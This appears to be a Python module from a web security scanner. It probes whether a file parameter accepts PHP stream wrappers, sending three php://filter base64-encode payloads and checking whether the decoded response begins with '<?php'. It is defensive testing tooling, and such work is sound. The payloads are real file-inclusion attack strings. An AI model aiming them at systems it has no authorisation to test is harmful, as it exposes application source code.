"""A file parameter that accepts a PHP stream wrapper reads the app's source.

`check_lfi_traversal_probe` asks a *nonexistent* marker for status/body deltas
and never confirms.  This probe asks a different question: does the parameter
accept `php://filter`, which makes PHP base64-encode a real file before
returning it?  The answer is checkable without reading a sensitive path — the
target is the application's own script, and the oracle is the decoded blob
starting with `<?php`.

Only three wrapper spellings are sent, all with `convert.base64-encode`, which
turns a file read into printable text.  `data://`, `expect://` and `phar://`
are deliberately absent: the first needs `allow_url_include`, the second
executes, and the third needs an uploaded archive.  GET only; four requests;
the decoded blob is measured, never stored.
"""
from __future__ import annotations

import base64
import binascii
import re
import urllib.parse

from app.capabilities.base import Context, Result, text

NAME = "lfi_wrapper_probe"
CATEGORY = "INPVAL"
MODE = "probe"
ANONYMOUS = True

_BLOB = re.compile(r"[A-Za-z0-9+/]{20,}={0,2}")
_PARAM_HINTS = ("file", "page", "path", "template", "doc", "view", "include",
                "load", "read", "src", "lang", "module")


def _param(ctx: Context) -> str:
    raw = ctx.setting("file_params") or []
    if isinstance(raw, str):
        raw = [raw]
    names = [str(p) for p in raw if str(p)]
    if not names:
        for row in ctx.routes:
            if str(row.get("method") or "GET").upper() != "GET":
                continue
            param = str(row.get("param") or "")
            if param:
                names.append(param)
    if not names:
        names = [k for k, _ in urllib.parse.parse_qsl(
            urllib.parse.urlsplit(ctx.base_url).query, keep_blank_values=True)]
    lowered = [n for n in names if any(h in n.lower() for h in _PARAM_HINTS)]
    return (lowered or names or [""])[0]


def _with_param(url: str, name: str, value: str) -> str:
    parts = urllib.parse.urlsplit(url)
    query = [(k, v) for k, v in urllib.parse.parse_qsl(
        parts.query, keep_blank_values=True) if k != name]
    query.append((name, value))
    return urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path,
                                    urllib.parse.urlencode(query), ""))


def _php_source(body: str) -> str:
    """Return the first base64 blob that decodes to a PHP source header."""
    for match in _BLOB.finditer(body):
        blob = match.group(0)
        try:
            raw = base64.b64decode(blob + "=" * (-len(blob) % 4))
        except (ValueError, binascii.Error):
            continue
        head = raw[:80].lstrip()
        if head.startswith(b"<?php") or head.startswith(b"<?="):
            return blob[:24] + "…"
    return ""


def run(ctx: Context) -> list[Result]:
    param = _param(ctx)
    if not param:
        return [Result(
            NAME, CATEGORY, "blocked",
            "No file-shaped parameter is available",
            "profile.routes needs a GET row with a param, or "
            "settings.file_params, or a query string on the base URL")]
    base = ctx.base_url
    script = urllib.parse.urlsplit(base).path.rsplit("/", 1)[-1] or "index.php"
    if not script.endswith(".php"):
        script = "index.php"
    baseline = ctx.get(_with_param(base, param, script))
    baseline_status = int(baseline.get("status") or 0)
    if baseline_status == 0:
        return [Result(
            NAME, CATEGORY, "blocked", "The baseline request failed",
            f"{param}: {baseline.get('error') or 'no response'}")]
    baseline_marker = _php_source(text(baseline))

    payloads = (
        ("direct", f"php://filter/convert.base64-encode/resource={script}"),
        ("parent", f"php://filter/convert.base64-encode/resource=../{script}"),
        ("no-extension", "php://filter/convert.base64-encode/resource=index"),
    )
    seen: list[str] = []
    for label, payload in payloads:
        response = ctx.get(_with_param(base, param, payload))
        status = int(response.get("status") or 0)
        body = text(response)
        marker = _php_source(body)
        seen.append(f"{label}={status}{' [php source]' if marker else ''}")
        if status == 0 or not marker:
            continue
        if baseline_marker and marker == baseline_marker:
            continue  # the page already carried the blob; not the wrapper
        return [Result(
            NAME, CATEGORY, "confirmed",
            "The file parameter accepts a PHP stream wrapper and returns source",
            f"parameter={param!r}; baseline={baseline_status} "
            f"(php-source={bool(baseline_marker)}); " + "; ".join(seen)
            + f"; the wrapper returned a base64 blob that decodes to a PHP "
              f"source header ({marker}), so the value reaches the filesystem "
              "reader instead of a template name",
            url=_with_param(base, param, payload), status=status,
            raw={"parameter": param, "payload": payload})]
    return [Result(
        NAME, CATEGORY, "negative",
        "The parameter did not return PHP source through a stream wrapper",
        f"parameter={param!r}; baseline={baseline_status}; " + "; ".join(seen)
        + "; a wrapper that is filtered, disabled or resolved as a literal "
          "path produces no decodable source blob",
        url=base, status=baseline_status)]
